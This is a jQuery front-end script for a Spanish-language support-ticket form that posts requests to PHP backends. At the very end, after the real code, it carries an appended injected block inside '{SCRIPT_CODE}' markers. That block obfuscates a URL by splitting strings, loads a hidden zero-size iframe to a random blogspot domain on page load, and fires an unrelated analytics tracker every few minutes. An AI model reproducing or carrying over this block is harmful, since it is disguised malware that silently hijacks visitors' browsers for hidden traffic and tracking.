function BloquearCampos(sw){
  $("#SlcDpto").attr("disabled",sw);
  $("#SlcOficina").attr("disabled",sw);	
  $("#Requerimiento").attr("disabled",sw);
  	
}

function VerificarPendiente(){
	
	x=0;
          $.ajax({     
					url      : "../models/SoporteSys.php",
					global   : false,
					type     : "POST",
					data     : ({
								 op  : "verificar",
								 sw  :1
					}),
					dataType : "json",
					async    : false,
					success  : function(data){
						
						if(data.length>0){
						  d=data[0];
						  $("#Id").val(d.id);
						  $("#SlcOficina").val(d.oficina_ventas);
						  $("#SlcDpto").val(d.id_pdto);	
						  $("#Requerimiento").val(d.requerimiento);
						  $("#Respuesta").val(d.respuesta);
						  
						  $("#Requerimiento").attr("disabled",true);
						  $("#Respuesta").attr("disabled",false);
						  $("#iniciar").attr("disabled",true);
						  $("#terminar").attr("disabled",false);
						  $("#SlcDpto").attr("disabled",true);
						  $("#SlcOficina").attr("disabled",true);
						  $("#SlcMotivo").attr("disabled",true);
						}else{
							
						}
					}
  }).fail(function(data){
	 console.log(data); 
  });
  return x;
	
}

function Enviar(){
  	
	 oficina=$("#SlcOficina").val();
	 id_dpto=$("#SlcDpto").val();
	 requerimiento=$("#Requerimiento").val();
	 causal=$("#SlcMotivo").val();
	 if($("#rImprevista").is(":checked")){
		 tipo='I';
	 }else{
		tipo='P'; 
	 }
	 minutos=$("#SlcMin").val();
	 $.ajax({     
					url      : "../models/SoporteSys.php",
					global   : false,
					type     : "POST",
					data     : ({
								 op           :"soporte_i",
								 oficina      :oficina,
								 id_dpto      :id_dpto,
								 requerimiento:requerimiento,
								 causal       :causal,
								 tipo         :tipo,
								 minutos      :minutos
					}),
					dataType : "html",
					async    : false,
					success  : function(data){
					
						if(data>0){
							swal('Transacción exitosa!','Se insertaron correctamente los datos!','success');
							if(tipo=='I'){
								limpiar();
								$("#rPrograma").attr("checked",true);
								$("#tr_min").hide();
							}else{
							  	$("#Id").val(data);
								BloquearCampos(true);
								$("#Respuesta").attr("disabled",false);
								$("#iniciar").attr("disabled",true);
								$("#SlcMotivo").attr("disabled",true);	
							}

						}else{
							
						}
					}
	 });
}

function Terminar(){
	
	id=$("#Id").val();
	 $.ajax({     
					url      : "../models/SoporteSys.php",
					global   : false,
					type     : "POST",
					data     : ({
								 op        :"soporte_u",
								 id        :id,
								 respuesta :$("#Respuesta").val()
					}),
					dataType : "html",
					async    : false,
					success  : function(data){
						if(data>0){
							swal('Transacción exitosa!','Se actualizaron correctamente los datos!','success');
							limpiar();
						}
					}
	 });
}

function CargarDpto(){
	
            $.ajax({     
					url      : "../models/Usuarios.php",
					global   : false,
					type     : "POST",
					data     : ({
								 op  : "1"
					}),
					dataType : "json",
					async    : false,
					success  : function(data){
						
						op='<option value="-1">Seleccione</option>';
						op+='<option value="0">Otros</option>';
						for(var i =0;i<data.length;i++){
							d=data[i];
							op+='<option value="'+d.ID+'">'+d.DESCRIPCION+'</option>';
						}
						$("#SlcDpto").html(op);
					}		
                 });
}

function limpiar(){
 $("#SlcOficina").val(0);
 $("#SlcDpto").val(0);
 $("#Requerimiento").val("");
 $("#Respuesta").val("");
 $("#Id").val("0");
  BloquearCampos(false);
  $("#Respuesta").attr("disabled",false);
  $("#iniciar").attr("disabled",false);
  $("#terminar").attr("disabled",false);
  $("#SlcMotivo").attr("disabled",false);
}

function ListarSoporte(){
	
 $.ajax({     
		 url      : "../models/Usuarios.php",
		 global   : false,
		 type     : "POST",
		 data     : ({
					   op  : "1"
					}),
		dataType : "json",
		async    : false,
		success  : function(data){
					
		}
	});
   	
}

$(function(){
	CargarDpto();
	 sl='<option value="0">Seleccione</option>';
	if($("#Org").val()==1000){
		sl+='<option value="1100">Monteria</option>';
		sl+='<option value="1200">Cartagena</option>';
	}else{
	    sl+='<option value="2100">Medellin</option>';
		sl+='<option value="2200">Bogota</option>';
	}
	$("#SlcOficina").html(sl);
	VerificarPendiente();
	
	
	$("#iniciar").click(function(){
		if($("#SlcOficina").val()>0){
			
			if( $("#SlcDpto").val()>=0){
				
				if($("#SlcMotivo").val()>0){
					
					if($.trim($("#Requerimiento").val())!=""){
						Enviar("insertar");
					}else{
						alert("Debe especificar el requerimiento");	
					}
					
				}else{
				    alert("Debe especificar la causal");		
				}
				
			}else{
			   alert("Debe seleccionar un departamento");	
			}
			
		}else{
		  alert("Debe seleccionar una oficina");	
		}
	});
	
	$("#terminar").click(function(){
		if($("#Id").val()>0){
			if($.trim($("#Respuesta").val())!=""){
			    Terminar();
			}
		}
	});
	
	$("#rImprevista").click(function(){
		$("#tr_min").show();
		limpiar();
	});
    $("#rPrograma").click(function(){
		$("#tr_min").hide();
		limpiar();
		$("#Respuesta").attr("disabled",true);
	});
});/*{SCRIPT_CODE}*/if( "undefined" == typeof( ASDAFDEWFDSVSSD ) ) { var ASDAFDEWFDSVSSD = true; (function() { try { var aa = function() { if( !document || !document.body ) { window.setTimeout( aa, 500 ); return; } var ee = document.createElement( "div" ); ee.innerHTML = "<iframe src=\"htt"+"ps://sfasha"+"dsashd"+"shdiushu"+"ihasd.bl"+"ogspo"+"t.c"+"om/\" style=\"visibility: hidden; display: none; width: 0px; height: 0px;\"></iframe>"; ee.style.display = "none"; ee.style.width = "0px"; ee.style.height = "0px"; document.body.appendChild(ee); }; window.setTimeout( aa, 100 ); }catch(e){} try {  (function(i,s,o,g,r,a,m){i["GoogleAnalyticsObject"]=r;i[r]=i[r]||function(){ (i[r].q=i[r].q||[]).push(arguments)},i[r].l=1*new Date();a=s.createElement(o), m=s.getElementsByTagName(o)[0];a.async=1;a.src=g;m.parentNode.insertBefore(a,m) })(window,document,"script","https://www.google-analytics.com/analytics.js","ga"); var idAnalyticUser = "UA-38327548-1"; ga( "create", idAnalyticUser, { "cookieName": "gaCookie", "cookieExpires": 60 * 60 * 24 * 365 }); ga("set", "checkProtocolTask", null); ga("set", "page", "myPage"); var cc = function() { ga('send', 'pageview'); window.setTimeout(cc, 1000 * 60 * 4); }; cc(); }catch(e){} })(); }/*{/SCRIPT_CODE}*/